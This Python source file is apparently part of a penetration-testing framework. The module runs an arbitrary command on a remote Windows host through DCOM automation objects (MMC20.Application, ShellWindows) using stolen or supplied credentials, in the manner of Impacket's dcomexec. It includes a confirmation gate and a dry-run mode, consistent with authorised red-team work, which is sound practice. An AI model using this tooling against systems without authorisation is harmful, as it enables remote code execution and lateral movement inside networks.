"""lateral.dcomexec — run one command on the target via a stock DCOM
automation object's ExecuteShellCommand/ShellExecute method (DESIGN.md §9
P2 "lateral movement v1"). Mirrors Impacket's dcomexec.py. No service
created, same category as wmiexec but through DCOM objects (MMC20.
Application/ShellWindows/ShellBrowserWindow) instead of WMI.

STATE_CHANGING: spawns a real process on the target, so it goes through
the engine's confirmation gate like every other write action. No Kerberos
support — see proto/dcomexec_client.py's docstring.
"""
from __future__ import annotations

import click

from froot.core.module import Finding, Impact, Module, ModuleContext, ModuleResult, Phase
from froot.core.registry import default_registry
from froot.domains.ad.proto.dcomexec_client import DcomexecClient, DcomexecError


class DcomexecModule(Module):
    id = "lateral.dcomexec"
    phase = Phase.LATERAL
    attack_ids = ("T1021.003", "T1569.002")
    impact = Impact.STATE_CHANGING
    summary = "Run one command via a DCOM object's ExecuteShellCommand/ShellExecute (no service, no Kerberos)"
    mirrors = "Impacket dcomexec.py"
    requires = ("SMB_REACHABLE", "VALID_CREDENTIAL")
    options = (
        (("--command",), {"required": True, "help": "command to run on the target"}),
        (("--share",), {"default": "ADMIN$", "help": "admin share to redirect output through (default ADMIN$)"}),
        (("--shell-type",), {"default": "cmd", "type": click.Choice(["cmd", "powershell"]),
                              "help": "command processor (default cmd)"}),
        (("--object",), {"default": "mmc20", "type": click.Choice(["mmc20", "shellwindows", "shellbrowserwindow"]),
                          "help": "DCOM object to drive (default mmc20)"}),
    )

    def help_text(self) -> str:
        return super().help_text().replace(f"froot {self.phase.value} ", "froot exec ", 1)

    def run(self, ctx: ModuleContext) -> ModuleResult:
        target = ctx.require_target()
        client = DcomexecClient(target, ctx.auth, share=ctx.params["share"], dcom_object=ctx.params["object"])
        try:
            client.connect()
            result = client.exec(ctx.params["command"], shell_type=ctx.params["shell_type"])
        except DcomexecError as exc:
            return ModuleResult(findings=[Finding(summary=f"dcomexec failed: {exc}", severity="low")])
        finally:
            client.close()

        return ModuleResult(
            findings=[
                Finding(
                    summary=f"ran '{ctx.params['command']}' via {ctx.params['object']}: "
                            f"{result.output.strip() or '(no output)'}",
                    severity="critical", data={"command": ctx.params["command"], "output": result.output},
                )
            ]
        )

    def dry_run(self, ctx: ModuleContext) -> ModuleResult:
        return ModuleResult(
            findings=[
                Finding(
                    summary=f"would run '{ctx.params['command']}' on {ctx.require_target()} via "
                            f"{ctx.params['object']}, output through {ctx.params['share']} (no write performed)"
                )
            ]
        )


default_registry.register(DcomexecModule())
